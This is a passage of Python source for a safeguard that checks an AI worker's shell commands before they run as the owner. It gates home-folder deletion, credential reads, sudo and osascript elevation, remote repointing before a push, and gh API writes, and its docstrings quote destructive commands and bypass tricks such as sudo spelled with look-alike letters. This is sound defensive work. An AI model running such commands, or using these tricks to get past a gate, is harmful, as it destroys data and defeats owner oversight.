    """Whether a word, its braces written out, may be `.` or `..`: nothing but dots outside its
    braces (`.g{i,}t`'s forms all hold a `g`), and a dot in it (`{a,b,c}`'s forms hold none)."""
    if "{" not in word or "." not in word:
        return word in {".", ".."}
    first, last = word.find("{"), word.rfind("}")
    return set(word[:first] + (word[last + 1 :] if last > first else "")) <= {"."}


def owners_home(word: str, home: Path) -> str:
    """A path written from the home folder (`home`) by its owner's name (`~evan/x`) as from `~`:
    the folder's name or the account's, in any case and with the letters macOS's file system
    folds (folded), as the shell finds a user's home here (`~EVAN`: QA's H-1 on 0.1.81 RC5)."""
    if word[:1] != "~" or word[1:2] in {"", "/", "+", "-"}:
        return word
    name, slash, tail = word[1:].partition("/")
    if folded(name) in owner_names(str(home)):
        return "~" + slash + tail
    return word


@functools.lru_cache(maxsize=8)
def owner_names(home: str) -> frozenset[str]:
    """The names `~<name>` finds the home folder by: its own, and the account's (folded)."""
    names = {folded(Path(home).name)}
    with contextlib.suppress(ImportError, KeyError, OSError, AttributeError):
        import pwd  # (Not on Windows.)

        names.add(folded(pwd.getpwuid(os.getuid()).pw_name))
    return frozenset(names)


def deleted_paths(name: str, given: list[str]) -> tuple[list[str], str]:
    """The paths a command deletes (`rm`'s, those of a `find` given `-delete`), and how its card
    names it."""
    if name == "rm":
        at = given.index("--") if "--" in given else len(given)
        return [w for w in given[:at] if w[:1] != "-"] + given[at + 1 :], "rm"
    if name != "find" or "-delete" not in given or empty_only(given):
        return [], ""  # (Only empty files and folders, QA's L-6.)
    at = 0
    while at < len(given) and (given[at] in FIND_LEADING or re.fullmatch(r"-O\d", given[at])):
        at += 1
    paths: list[str] = []
    while at < len(given) and given[at][:1] not in {"-", "(", "!", ")", ","}:
        paths.append(given[at])
        at += 1
    return paths or ["."], "find … -delete"


FIND_BRANCHES = frozenset({"!", "-not", "-o", "-or", ",", "(", ")"})


def empty_only(given: Sequence[str]) -> bool:
    """Whether a find's expression deletes only empty files and folders: one plain conjunction
    (no `!`, `-not`, `-o`, `-or`, `,` or parentheses) with `-empty` before its `-delete` (QA's
    N-1 on 201f7d9f: `find ~ ! -empty -delete`, `find ~ -empty -o -delete` delete the rest)."""
    if "-empty" not in given or FIND_BRANCHES & set(given):
        return False
    return given.index("-empty") < given.index("-delete")


def python_deletes_home(given: list[str], here: tuple[str, ...] | None, home: Path) -> bool:
    """Whether Python's `-c` code deletes the home folder (or one above it) with `rmtree`: given
    the home folder as Python writes it (HOME_IN_PYTHON) or as a string path_reached reads."""
    code = next((given[at + 1] for at, word in enumerate(given[:-1]) if word == "-c"), "")
    if "rmtree" not in code:
        return False
    for match in RMTREE_GIVEN.finditer(code):
        argument = match.group(1).strip()
        if PYTHON_WRAPPED.fullmatch(HOME_IN_PYTHON.sub("\x01", argument)):
            return True
        if (string := PYTHON_STRING.fullmatch(argument)) is not None:
            path = path_reached(owners_home(string.group(2), home), here)
            if path is not None and home_or_above(path, home):
                return True
    return False


def home_or_above(path: tuple[str, ...], home: Path) -> bool:
    """Whether a path reached (path_reached) is the home folder (`home`), a folder above it, or
    every entry at the top of one (its last part a pattern of wildcards: EVERYTHING), as the
    shell matches those."""
    names = home.parts[1:]
    parts = list(path[1:]) if path[0] == "/" else [*names, *path[1:]]
    if parts and EVERYTHING.fullmatch(parts[-1]):
        parts.pop()
    return len(parts) <= len(names) and all(
        matches_one((name,), part) or matches_one((folded(name),), folded(part))
        for name, part in zip(names, parts, strict=False)
    )  # (As written, as the shell's pattern; and as macOS's file system finds it: folded.)


def floor_unread(
    command: str, cwd: str, own: frozenset[str], depth: int = 0, folders: Iterable[str] = ()
) -> str | None:
    """What the floor can't read in a line (the block above), whatever it names."""
    if len(command) > MOST_LINE:
        return TOO_LONG
    try:
        commands = line_commands(command)
    except TooComplexError:
        return TOO_COMPLEX
    check = lambda text: floor_line(text, cwd, own, None, depth + 1, folders)  # noqa: E731
    # (The owner's credentials first: never, whatever else the line can't be read for.)
    if reason := credentials_reason(command, commands, cwd):
        return reason
    if definitions_unread(commands):
        return DEFINED_UNREAD
    if reason := names_unread(commands, check):
        return reason
    if fed_unread(command) and (
        owner_words(command) or DECODES.search(squashed(command)) or hides(command)
    ):
        return FED_UNREAD
    if gh_copied(commands, squashed(command), cwd):
        return GH_COPIED
    if reason := renamed_or_unfound(commands, cwd, own):
        return reason
    return git_runs(commands, check)


def plain_words(words: Sequence[str]) -> list[str]:
    """A command's words but its redirections (and the files they name)."""
    found: list[str] = []
    skip = False
    for word in words:
        if skip:
            skip = False
        elif isinstance(word, Redirecting):
            skip = not word[word.at :].lstrip("<>&|")
            if word[: word.at]:
                found.append(word[: word.at])  # (`a>b`: `a` is a word.)
        else:
            found.append(word)
    return found


def floor_denial(
    row: dict,
    request: Any,
    own: Iterable[str] = (),
    servers: dict | None = None,
    folders: Iterable[str] = (),
    prs: Iterable[str] = (),
    repos: Iterable[str] = (),
    lifted: bool = False,
    facts: dict[str, dict] | None = None,
    unverified: Iterable[str] = (),
    elsewhere: bool = False,
    repo_elsewhere: bool = False,
    comments: Iterable[str] = (),
) -> str | None:
    """Why no worker may do this as the owner as it is, whatever its mode (the floor above);
    None when it may. A Gated refusal waits for the owner's OK (Events makes its card); `lifted`:
    they gave it for this very request. `own`: the branches that are the worker's own (its
    checkouts'); `servers`: the MCP servers of Settings (a GitHub one under another name is
    GitHub's too); `folders`: the worker's own folders (its workspace, its checkouts but shared
    ones), where a branch it made itself is its own too (branches_made); `prs`: the PRs its
    tasks opened ("owner/repo#n", lowercase) whose head is its own work, which it may close
    deleting their branch (a merge of any PR runs at once); `unverified`: those whose head can't
    be told to be (head_is_own); `repos`: the repositories
    they created ("owner/repo"), its own; `facts`: GitHub's word on repositories (Gated.wanted);
    `elsewhere`: an earlier line of its shell sent gh to another host (other_host);
    `repo_elsewhere`: one may have set GH_REPO (sets_gh_repo); `comments`: those its tasks posted
    (OWN_COMMENTS), which it may delete at once."""
    if row["role"] != WORKER:
        return None
    kind = getattr(request, "kind", "")
    if kind not in {"mcp", "shell"}:
        return None
    command = (getattr(request, "full_command_text", "") or "") if kind == "shell" else ""
    wanted: set[str] = set()
    tokens = (
        (OWN_PRS, OWN_PRS.set(frozenset(label.lower() for label in prs))),
        (UNVERIFIED_PRS, UNVERIFIED_PRS.set(frozenset(label.lower() for label in unverified))),
        (HOST_ELSEWHERE, HOST_ELSEWHERE.set(elsewhere)),
        (ONE_WORDS, ONE_WORDS.set(frozenset())),
        (GH_REPO_EARLIER, GH_REPO_EARLIER.set(repo_elsewhere)),
        (OWN_REPOS, OWN_REPOS.set(frozenset(repo.lower() for repo in repos))),
        (FACTS, FACTS.set({name.lower(): found for name, found in (facts or {}).items()})),
        (LIFTED, LIFTED.set(lifted)),
        (WANTED, WANTED.set(wanted)),
        (OWN_BRANCHES, OWN_BRANCHES.set(frozenset(own))),
        (OWN_COMMENTS, OWN_COMMENTS.set(frozenset(comments))),
    )
    try:
        if kind == "mcp":
            return mcp_floor(request, servers)
        folder = run_folder(row, request)  # (Where it runs: the Codex lane on 0.1.77 RC1.)
        ONE_WORDS.set(one_words(command))
        reason = floor_line(command, folder, frozenset(own), request, 0, folders)
        if reason in UNREAD_LINES and not owner_words(command):
            reason = None  # (0.1.77, R6: as a script runs; one that names the owner's: plainly.)
        if isinstance(reason, Gated) and reason == DEFAULT_PUSH and not lifted:
            reason = unchained_push(command, folder, frozenset(own), request, folders) or reason
        if isinstance(reason, Gated) and not lifted:
            # What else the line holds: one that never runs, an OK would not let run (no card).
            LIFTED.set(True)
            reason = floor_line(command, folder, frozenset(own), request, 0, folders) or reason
            if isinstance(reason, Gated):
                LIFTED.set(False)
                reason.parts = gated_parts(command, folder, frozenset(own), request, folders)
                if card_kind(reason.base) == KIND_PUSH and (
                    repointed := repointing_parts(command, folder)
                ):
                    reason.repointed = repointed
                    if reason.parts != (command.strip(),):
                        reason.parts = tuple(sorted({*reason.parts, *repointed}, key=command.find))
                reason.says = posted_words(command, folder)
                reason.fills = posted_fills(command)
                reason.visibility = card_visibility(
                    reason, command, folder, frozenset(own), request, folders
                )
    except Exception as exc:  # Any failure to check refuses, saying so.
        reason = f"{NOT_CHECKED} ({type(exc).__name__})"
    finally:
        for var, token in reversed(tokens):
            var.reset(token)  # type: ignore[attr-defined]
    return floor_said(reason, wanted) if reason else None


# What a push's card says of the parts of its line that point a remote elsewhere first (0.1.81,
# page QA's HC30-L1: `git config remote.origin.url <addr> && git push origin HEAD` named the push
# to the default branch alone, not where it goes).
REMOTE_REPOINTED = "a remote pointed elsewhere in the same line ({parts})"


def repointing_parts(command: str, cwd: str) -> tuple[str, ...]:
    """The parts of a line (line_parts; the whole of one of a part) that add a remote or point
    one elsewhere, as line_remotes reads each, where a `git push` of the line may go (pushes:
    to that remote; one naming none, or a URL's rewrite, `*`: any): what a push's card names
    beside it; none where it can't be read (what the card says, never whether it waits)."""
    if not REMOTE_CHANGES.search(command) and not REMOTE_CHANGES.search(squashed(command)):
        return ()
    found: list[str] = []
    try:
        pushed: set[str | None] = {push.remote for push in pushes(command, cwd)}
        for text, _ in (line_parts(command) or [(command.strip(), "")]) if pushed else ():
            names: set[str | None] = set(line_remotes(text, cwd))
            if names and ("*" in names or names & pushed or pushed & {"", None}):
                found.append(text)
    except Exception:  # (Not read: the card names the push alone.)
        return ()
    return tuple(found)


def card_visibility(
    reason: Gated, command: str, cwd: str, own: frozenset[str], request: Any, folders: Iterable[str]
) -> bool:
    """Whether the card of a line the floor holds is one whose OK may change a repository's
    visibility (Gated.visibility): by its reason, or that of a part it names, read alone
    (visibility_card; 0.1.79 RC2's QA, R2-1: `git push origin main && uv run gh repo edit …`).
    What those reads would ask GitHub of is not the line's; one that fails counts as none."""
    if visibility_card(reason.reason):
        return True

    def held_for(part: str) -> str:
        try:
            return getattr(floor_line(part, cwd, own, request, 0, folders), "reason", "")
        except Exception:  # (A part it can't read alone: none.)
            return ""

    token = WANTED.set(set())
    try:
        return any(
            visibility_card(held_for(part))
            for part in reason.parts
            if part.strip() != command.strip()
        )
    finally:
        WANTED.reset(token)


def unchained_push(
    command: str, cwd: str, own: frozenset[str], request: Any, folders: Iterable[str]
) -> str | None:
    """PUSH_UNCHAINED for a line whose push to a default branch the floor holds (DEFAULT_PUSH)
    only for the steps before it the line doesn't join with `&&` (chained_to_push): the same
    line with its `;` and new lines made `&&` runs (K8c); else None."""
    if chained_to_push(command) or not re.search(r"\b(?:cd|pushd)\b", command):
        return None
    parts = line_parts(command)
    if parts is None or not 1 < len(parts) <= MOST_PARTS:
        return None
    joined = "".join(
        f"{text} && " if joiner in {";", "\n"} else f"{text} {joiner} " if joiner else text
        for text, joiner in parts
    )
    if floor_line(joined, cwd, own, request, 0, folders) is not None:
        return None
    return gated(PUSH_UNCHAINED)


def posted_words(command: str, cwd: str = "") -> tuple[str, ...]:
    """The words each comment, review or approval of a line posts, in order, as its card marks
    them (0.1.73 RC6-1): gh's `--body` (`-b`; a close's or a reopen's `--comment`), the last one
    given, as gh posts it; a REST write's `body` fields, a GraphQL mutation's `body` arguments;
    words written out as `"$(cat <<'EOF'` … `)"`, as those lines are; a file's text (0.1.77, R8:
    body_file, from the line's folder in `cwd`)."""
    token = GH_HERE.set(line_folder(command, cwd))
    try:
        return tuple(words_posted(command))
    finally:
        GH_HERE.reset(token)


def words_posted(command: str) -> list[str]:
    """posted_words' words, each as posted (said_value: a file's text, from the folder its gh
    runs in; none known where another command gives it its own, gh_runs_in_own)."""
    parsed = shell_commands(command)
    if parsed is None:
        return []
    commands, inside = parsed
    said = said_commands(command) if inside else None
    movers = bool(GH_MOVERS.search(squashed(command)))
    found: list[str] = []
    for index, (_, words) in enumerate(commands):
        words = list(said[index]) if said else words
        rest, _ = unwrapped(words)
        if not rest or program_of(rest[0]) != "gh":
            continue
        path, after = gh_path(rest[1:])
        given = [*leading_options(rest[1 : len(rest) - len(after)]), *after]
        group, name = (*path, "", "")[:2]
        with gh_runs_in_own(words, rest, movers):
            if group == "api":
                posted = api_said(given)
            elif (group, name) == ("pr", "review"):
                posted = flag_words(gh_flags(given, REVIEW_FLAGS), "--body")
            elif (group, name) in GH_POST_FLAGS:
                flag = "--body" if name == "comment" else "--comment"
                posted = flag_words(gh_flags(given, GH_POST_FLAGS[(group, name)]), flag)
            else:
                posted = []
            found += [said_value(word) for word in posted]
    return found


def flag_words(flags: "GhFlags", flag: str) -> list[str]:
    """The words a gh command's flag posts, the last one given; else its `--body-file`'s (R8)."""
    if words := flags.values.get(flag, [])[-1:]:
        return list(words)
    files = flags.values.get("--body-file", [])[-1:] if flag == "--body" else []
    return [body_file(files[0]) or "" for _ in files]


def api_said(words: list[str]) -> list[str]:
    """The words a `gh api` write posts (posted_words): its `body` fields', and the `body`
    arguments of a GraphQL document its `query` holds."""
    _, endpoint, fields, typed, _, _ = gh_api_options(words)
    return fields_said(fields, endpoint, typed)


def fields_said(fields: list[str], endpoint: str, typed: Iterable[str] = ()) -> list[str]:
    """The words `gh api`'s fields post (api_said): `body`'s (a file's text, `-F body=@note.md` or
    `"$(cat note.md)"`: R8), a GraphQL `query`'s `body` arguments."""
    found: list[str] = []
    typed = list(typed)
    for given in fields:
        key, _, value = given.partition("=")
        if isinstance(given, FileSaid) and key == "body":
            found.append(field_value(given))
        elif key == "body" and value[:1] == "@" and any(given is one for one in typed):
            found.append(body_file(value[1:]) or value)
        elif key == "body":
            found.append(value)
        elif key == "query" and api_path(endpoint) == "graphql":
            tokens = gql_tokens(value) or []
            for at in range(len(tokens) - 2):
                if tokens[at] == ("name", "body") and tokens[at + 1] == ("punct", ":"):
                    kind, text = tokens[at + 2]
                    if kind in {"string", "block"}:
                        found.append(gql_string_value(kind, text))
    return found


# What gh fills in as it runs in a `gh api` -F value (gh's fillPlaceholders; 0.1.75, QA's RC1-5 of
# 0.1.74: `-F body='{branch}'` posted the branch's name), not in a -f one: the owner and name of
# the repository it works on there, and the branch. The card marks such words as written and
# says so (SAYS_FILLED).
GH_PLACEHOLDERS = re.compile(r"\{(?:owner|repo|branch)\}|:(?:owner|repo|branch)(?![A-Za-z0-9_])")
SAYS_FILLED = (
    "gh fills in {owner}, {repo} and {branch} (and :owner, :repo, :branch) in these words as it "
    "runs: the owner and name of the repository it works on there, and the branch."
)


def posted_fills(command: str) -> bool:
    """Whether the words a line's `gh api` writes post (posted_words) hold what gh fills in as it
    runs: a placeholder in a -F value's words (GH_PLACEHOLDERS)."""
    if "-F" not in command and "--field" not in command:
        return False
    parsed = shell_commands(command)
    if parsed is None:
        return False
    commands, inside = parsed
    said = said_commands(command) if inside else None
    for index, (_, words) in enumerate(commands):
        rest, _ = unwrapped(list(said[index]) if said else words)
        if not rest or program_of(rest[0]) != "gh":
            continue
        path, after = gh_path(rest[1:])
        if path[:1] == ["api"]:
            given = [*leading_options(rest[1 : len(rest) - len(after)]), *after]
            _, endpoint, _, typed, _, _ = gh_api_options(given)
            if any(GH_PLACEHOLDERS.search(said) for said in fields_said(typed, endpoint)):
                return True
    return False


GQL_ESCAPES = {'"': '"', "\\": "\\", "/": "/", "b": "\b", "f": "\f", "n": "\n", "r": "\r",
               "t": "\t"}  # fmt: skip
GQL_ESCAPED = re.compile(r'\\(?:u\{([0-9A-Fa-f]{1,6})\}|u([0-9A-Fa-f]{4})|(["\\/bfnrt]))')


def gql_string_value(kind: str, text: str) -> str:
    """A GraphQL string's value, as its spec has it: a string's escapes read (`\\n`, `\\u00e9`,
    a surrogate pair as its one character); a block string's lines without their common
    indentation, and without blank lines first and last, `\\\"\"\"` a triple quote."""
    if kind == "string":
        value = GQL_ESCAPED.sub(
            lambda found: GQL_ESCAPES[found[3]] if found[3] else chr(int(found[1] or found[2], 16)),
            text[1:-1],
        )
        return value.encode("utf-16", "surrogatepass").decode("utf-16", "replace")
    lines = text[3:-3].replace('\\"""', '"""').replace("\r\n", "\n").replace("\r", "\n").split("\n")
    indents = [len(line) - len(line.lstrip(" \t")) for line in lines[1:] if line.strip(" \t")]
    common = min(indents, default=0)
    lines = lines[:1] + [line[common:] for line in lines[1:]]
    while lines and not lines[0].strip(" \t"):
        lines.pop(0)
    while lines and not lines[-1].strip(" \t"):
        lines.pop()
    return "\n".join(lines)


# The most top-level commands of a line read one by one for those that need the OK (gated_parts):
# each read after those before it that it doesn't hold, as they run there (a `cd`, a variable, a
# function); past MOST_PARTS_READ characters, after those of them that may change how it is read
# (part_moves), as reading the line up to each would read it up to MOST_PARTS times.
MOST_PARTS = 8
MOST_PARTS_READ = 16_384


def gated_parts(
    command: str, cwd: str, own: frozenset[str], request: Any, folders: Iterable[str]
) -> tuple[str, ...]:
    """The parts of a line the floor holds for the owner's OK, as the line writes them (what its
    card shows first, before the whole: HC7-1): each of its top-level commands (line_parts) the
    floor holds where it runs, read after those before it it doesn't hold (in a line longer
    than MOST_PARTS_READ, those that may change how it is read: part_moves, up to that many
    characters). Every part after one held that may change how the rest is read, or one held
    as no OK lets run, is named too (RC4-1: `cd $(gh config set …) && git push origin main`).
    The line with the parts named made `true` (those it ends with, left out) must need nothing
    more, else the whole is named: the whole too when the line is one part, or more than
    MOST_PARTS, or none is held."""
    parts = line_parts(command)
    whole = (command.strip(),)
    if parts is None or len(parts) < 2 or len(parts) > MOST_PARTS:
        return whole
    alone = len(command) > MOST_PARTS_READ
    named: list[int] = []
    kept, held, blind = "", {}, False
    for at, (text, joiner) in enumerate(parts):
        if blind:
            named.append(at)
            continue
        read = kept + text
        if read not in held:  # (A part read as one before it was: its answer.)
            held[read] = floor_line(read, cwd, own, request, 0, folders)
        if reason := held[read]:
            named.append(at)
            blind = not isinstance(reason, Gated) or part_moves(text)
        elif not alone or part_moves(text):
            kept += text + joiner
            blind = len(kept) > MOST_PARTS_READ
    if not named:
        return whole
    if not alone and gh_later(command):
        named = sorted({*named, *later_gh_parts(parts, named, cwd, own, request, folders)})
    free = [at for at in range(len(parts)) if at not in named]
    if free:  # (Up to the last part not named: one read already when it is the first.)
        rest = "".join(
            ("true" if at in named else text) + joiner
            for at, (text, joiner) in enumerate(parts[: free[-1]])
        )
        rest += parts[free[-1]][0]
        if rest not in held:
            held[rest] = floor_line(rest, cwd, own, request, 0, folders)
        if held[rest]:
            return whole  # (What else of it the floor holds, its parts can't tell.)
    return tuple(parts[at][0] for at in named)


def later_gh_parts(
    parts: Sequence[tuple[str, str]],
    named: Sequence[int],
    cwd: str,
    own: frozenset[str],
    request: Any,
    folders: Iterable[str],
) -> list[int]:
    """In a line that may run a gh after what follows it (gh_later), the parts that name gh the
    OK is for too: each not named without which (made `true`) the line runs (HC20-I1 on 0.1.77:
    `(sleep 1; gh api -X DELETE …) & git remote set-url origin …` named the set-url alone)."""
    found: list[int] = []
    for at, (text, _) in enumerate(parts):
        if at in named or not (GH_WORD.search(text) or GH_WORD.search(squashed(text))):
            continue
        line = "".join(
            ("true" if index == at else part) + joiner for index, (part, joiner) in enumerate(parts)
        )
        if floor_line(line, cwd, own, request, 0, folders) is None:
            found.append(at)
    return found


# What a part of a line may change for those after it (part_moves): a variable set in an
# expansion or arithmetic, a function's definition, CDPATH; the shell's commands that may set,
# define or go elsewhere (SETTING_COMMANDS, zsh's); git's commands but those that change nothing
# a later one is read by (GIT_STILL; a push that sets no upstream); gh's that change what git or
# gh find after them (a default repository, a clone, a checkout, an alias, a sign-in).
PART_SETS = re.compile(r"\$\{[^}]*=|\(\(|\(\s*\)|\bCDPATH\b")
PART_MOVES = SETTING_COMMANDS | {"setopt", "unsetopt", "chdir", "vared", "integer", "float",
                                 "functions", "autoload", "zmodload", "noglob", "rehash",
                                 "unhash"}  # fmt: skip
GIT_STILL = frozenset({"push", "status", "log", "diff", "show", "fetch", "add", "commit",
                       "rev-parse", "ls-files", "ls-remote", "grep", "blame", "describe",
                       "shortlog", "ls-tree", "cat-file", "merge-base", "rev-list", "show-ref",
                       "for-each-ref", "help", "version"})  # fmt: skip
PUSH_UPSTREAM = re.compile(r"--set-upstream$|-[^-]*u")
GH_MOVES = frozenset({"alias", "auth", "extension", "ext", "codespace", "cs"})
GH_MOVES_COMMANDS = frozenset({("repo", "set-default"), ("repo", "clone"), ("repo", "fork"),
                               ("repo", "create"), ("repo", "new"), ("repo", "rename"),
                               ("repo", "sync"), ("pr", "checkout"),
                               ("gist", "clone")})  # fmt: skip


@functools.lru_cache(maxsize=64)
def part_moves(text: str) -> bool:
    """Whether a part of a line (line_parts) may change how the floor reads the parts after it:
    what PART_SETS finds; a line it can't read; of the commands it runs itself (not those of a
    substitution or `sh -c`, run by another shell), a loop's, an assignment alone, a name the
    line makes up, one of PART_MOVES (`eval`, `source`; `printf` only with `-v`), git but
    GIT_STILL's commands, gh's of GH_MOVES or one it doesn't know (an alias, an extension)."""
    if PART_SETS.search(text):
        return True
    try:
        parsed = shell_commands(marked(text))
    except TooComplexError:
        return True
    for _, words in parsed[0] if parsed else ():
        rest = unwrapped(words)[0]
        if not rest or words[:1] in (["for"], ["select"]) or made_up(rest[0]):
            return True
        name, given = program_of(rest[0]), list(rest[1:])
        if name == "printf":
            if any(word.startswith("-v") for word in given):
                return True
        elif name in PART_MOVES:
            return True
        elif name == "git":
            command = git_subcommand(given)
            if not command or command[0] not in GIT_STILL:
                return True
            if command[0] == "push" and any(PUSH_UPSTREAM.match(word) for word in command):
                return True
        elif name == "gh":
            path, _ = gh_path(given)
            if not path or path[0] in GH_MOVES or path[0] not in GH_GROUPS:
                return True
            if tuple(path[:2]) in GH_MOVES_COMMANDS:
                return True
    return False


# What a line's top level is read by (line_parts): a run of what is none of these, a heredoc's
# start (its end word, quoted or not, `<<-` stripping tabs), and what joins two commands.
PLAIN_TOP = re.compile(r"[^\\'\"`#$()<\n;&|]+")
HEREDOC_AT = re.compile(r"<<(-?)[ \t]*(['\"]?)([^\s'\"<>;&|()]+)\2")
JOINERS = ("&&", "||", ";;", ";", "&", "\n")


def line_parts(line: str) -> list[tuple[str, str]] | None:
    """A line's top-level commands as it writes them (stripped), each with what joins it to the
    next (";", "&&", "||", "&", a newline; "" for the last): a quote, a substitution or a
    subshell, a comment and a heredoc's body kept whole in theirs; a pipeline one command. None
    when it can't be read so (an unclosed quote or parenthesis, a heredoc without its end)."""
    parts: list[tuple[str, str]] = []
    start = index = 0
    size, ends = len(line), []
    while index < size:
        if run := PLAIN_TOP.match(line, index):
            index = run.end()
            continue
        char = line[index]
        if char == "\\":
            index += 2
        elif char in "'\"`":
            index = top_quote_end(line, index)
        elif char == "(":
            index = top_paren_end(line, index + 1)
        elif char == "$":
            index = top_paren_end(line, index + 2) if line.startswith("$(", index) else index + 1
        elif char == ")":
            return None
        elif char == "#":
            word_start = index == 0 or line[index - 1] in " \t\n;&|("
            end = line.find("\n", index) if word_start else index + 1
            index = size if end < 0 else end
        elif line.startswith("<<<", index):
            index += 3  # (A string given in, not a heredoc.)
        elif char == "<" and (heredoc := HEREDOC_AT.match(line, index)):
            ends.append((heredoc.group(3), bool(heredoc.group(1))))
            index = heredoc.end()
        elif char == "<" or (char == "|" and not line.startswith("||", index)):
            index += 2 if line.startswith("|&", index) else 1  # (`|&`: a pipe, its errors too.)
        else:
            joiner = next(joiner for joiner in JOINERS if line.startswith(joiner, index))
            if joiner == "&" and (
                (index and line[index - 1] in "<>") or line[index + 1 : index + 2] == ">"
            ):
                index += 1  # (`2>&1`, `>&2`, `&>log`: a redirection.)
                continue
            if joiner == "\n" and ends:
                index = top_heredocs_end(line, index + 1, ends)
                ends = []
                if index is None:
                    return None
                if index >= size:
                    break
            parts.append((line[start:index].strip(), joiner))
            index += len(joiner)
            start = index
        if index < 0:
            return None
    if ends:
        return None
    parts.append((line[start:].strip(), ""))
    return [(text, joiner) for text, joiner in parts if text]


# What a quote or a parenthesis at a line's top level ends at, or holds that matters there
# (top_quote_end, top_paren_end): read from one of these to the next, not a character at a time.
TOP_QUOTE_STOPS = {'"': re.compile(r'[\\"]|\$\('), "`": re.compile(r"[\\`]")}
TOP_PAREN_STOPS = re.compile(r"[\\'\"`()]")


def top_quote_end(line: str, index: int) -> int:
    """Past the quote that opens at `index` ('…', "…" with what is substituted in it, `…`); -1
    when it isn't closed."""
    quote, index = line[index], index + 1
    if quote == "'":
        return line.find("'", index) + 1 or -1
    stops = TOP_QUOTE_STOPS[quote]
    while stop := stops.search(line, index):
        at = stop.start()
        if line[at] == "\\":
            index = at + 2
        elif line[at] == quote:
            return at + 1
        elif (index := top_paren_end(line, at + 2)) < 0:  # (`$(` in double quotes.)
            return -1
    return -1


def top_paren_end(line: str, index: int) -> int:
    """Past the ")" that closes a "(" just before `index`, what is quoted or nested in it read
    as such; -1 when none does."""
    depth = 1
    while stop := TOP_PAREN_STOPS.search(line, index):
        at = stop.start()
        char = line[at]
        if char == "\\":
            index = at + 2
        elif char in "'\"`":
            if (index := top_quote_end(line, at)) < 0:
                return -1
        else:
            depth += 1 if char == "(" else -1
            index = at + 1
            if depth == 0:
                return index
    return -1


def top_heredocs_end(line: str, index: int, ends: list[tuple[str, bool]]) -> int | None:
    """Where the heredocs a line's command opened end, their bodies from `index` (the line after
    it): at the newline after the last one's end word (len(line) at the text's end); None when
    one's end word isn't found. Each end word's line found by a regex, not a line at a time."""
    found = index - 1
    for word, tabs in ends:
        ending = re.compile(("^\t*" if tabs else "^") + re.escape(word) + "$", re.MULTILINE)
        if index > len(line) or not (end := ending.search(line, index)):
            return None
        found, index = end.end(), end.end() + 1
    return found


# What a card says to the owner (Gated.reason) where the floor's words to the worker steer it or
# speak to it (Page QA's P77-2 and P77-3 on 2bddfd73: "name the branch itself", "add_repo gives
# you a worktree" in the owner's card): what the worker wants to do and why it waits, said of
# it; its refusal keeps its own words (the Gated's text, floor_said).
CARD_WORDS = {
    UNREADABLE_PUSH: (
        "a push whose branch the floor can't tell from the line (a variable or a substitution, "
        "or what runs before it: a switch, a `.git` copied in)"
    ),
    GH_API_UNREAD: (
        "a GraphQL request whose query its card can't show (read from a file, a variable or "
        "`--input`): it may write to GitHub as the owner"
    ),
    UNSAID_REPO: (
        "creating a repository whose visibility the command doesn't say (it may be public)"
    ),
    SUDO_REFUSED: "running a command with sudo",
    FED_UNKNOWN: "feeding a shell code Chief of Staff can't read, which may run sudo",
}
# The worker's words in reasons made of others (a tool's name and its reason, gh api's
# endpoints), as the owner reads them.
CARD_PHRASES = (
    (" your tasks ", " its tasks "),
    (" not one of yours", " not its own"),
    (" while you ask first", " while this worker asks first"),
    ("; `-X GET` reads)", ")"),
    (": gh pr edit with its number can)", ")"),
)


def card_words(reason: str) -> str:
    """A refusal's reason as its card says it to the owner: CARD_WORDS', the worker's phrases in
    it the owner's (CARD_PHRASES)."""
    words = CARD_WORDS.get(reason, reason)
    for worker, owner in CARD_PHRASES:
        words = words.replace(worker, owner)
    return words


# What an Ask-first card says a line held as SUDO_REFUSED runs its command with (page QA's HC35-L2
# on 0.1.81: every such card said sudo, dzdo's and osascript's too). Its words alone: what is held,
# and as what (Gated.base), is runs_elevated's.
AS_ROOT = "running a command as root or another user"
ADMIN_PRIVILEGES = "running a command with administrator privileges, through osascript"
# The most programs of a line told apart (each reads the line once more).
MOST_ELEVATORS_NAMED = 3


def elevators_named(command: str) -> list[str]:
    """The programs of runs_elevated a line's text names, however spelled, in order; osascript
    where it asks for administrator privileges."""
    text = squashed(command)
    if "\\" in command:
        text += " " + squashed(PRINTED_BREAKS.sub(" ", command))
    admin = ["osascript"] if "osascript" in text and ADMIN_SCRIPT.search(text) else []
    return list(dict.fromkeys([*ELEVATOR_WORD.findall(text), *admin]))


def elevated_words(command: str) -> str:
    """What a line that runs_elevated holds runs its command with, as its card says it: the one
    program it names; of a few, each it would be held for with the others' names made `true`;
    no name where that can't be told."""
    names = elevators_named(command)
    if len(names) > MOST_ELEVATORS_NAMED:
        return AS_ROOT
    if len(names) > 1:
        used = []
        for name in names:
            alone = command
            for other in names:
                if other != name:
                    alone = re.sub(rf"(?i)(?<![\w.-]){other}(?![\w.-])", "true", alone)
            if elevators_named(alone) != [name]:
                return AS_ROOT
            if runs_elevated(alone):
                used.append(name)
        names = used
    if names == ["sudo"]:
        return CARD_WORDS[SUDO_REFUSED]
    if names == ["osascript"]:
        return ADMIN_PRIVILEGES
    return f"{AS_ROOT}, with {' and '.join(names)}" if names else AS_ROOT


# The letters a font may draw as another than the one the file system finds (APFS_LETTERS, and
# the Kelvin sign), and a word of a line that may hold one.
LOOK_ALIKES = re.compile(f"[\u212a{''.join(APFS_LETTERS)}]")
BARE_WORD = re.compile(r"[^\s'\"`;&|(){}<>$=\\/]+")


def names_read_as(command: str) -> dict[str, str]:
    """The programs a line runs whose name is spelled with such a letter, each as written and as
    the system finds it (program_of): its card says so, as sudo spelled with the long s (U+017F)
    draws like "fudo" (page QA's HC38-L1 on 0.1.81). Not a word a line only says (`Straße`)."""
    if not LOOK_ALIKES.search(command):
        return {}
    try:
        commands = line_commands(command)
    except TooComplexError:
        commands = ()
    found = [
        name
        for words, rest in commands
        for word in [*words[: max(0, len(words) - len(rest))], *rest[:1]]
        if "=" not in word and LOOK_ALIKES.search(name := word.rsplit("/", 1)[-1])
    ]
    # (Where a runner or a shell it feeds runs it, `npx …`, `echo '…' | sh`: what Ask first holds.)
    found += [
        word
        for word in dict.fromkeys(BARE_WORD.findall(command))
        if LOOK_ALIKES.search(word)
        and folded(word) in ELEVATORS | {"osascript"}
        and not any(word in name for name in found)
    ]
    return {word: read for word in found if (read := program_of(word)).isascii()}


def floor_said(reason: str, wanted: Iterable[str]) -> str:
    """What a worker is told of the floor's refusal: what waits for the owner's OK, and how (a
    Gated text, its reason and the repositories it would be read by kept on it); what never
    runs; what to write plainly."""
    if isinstance(reason, Gated):
        tail = FLOOR_WAIT.format(card="")
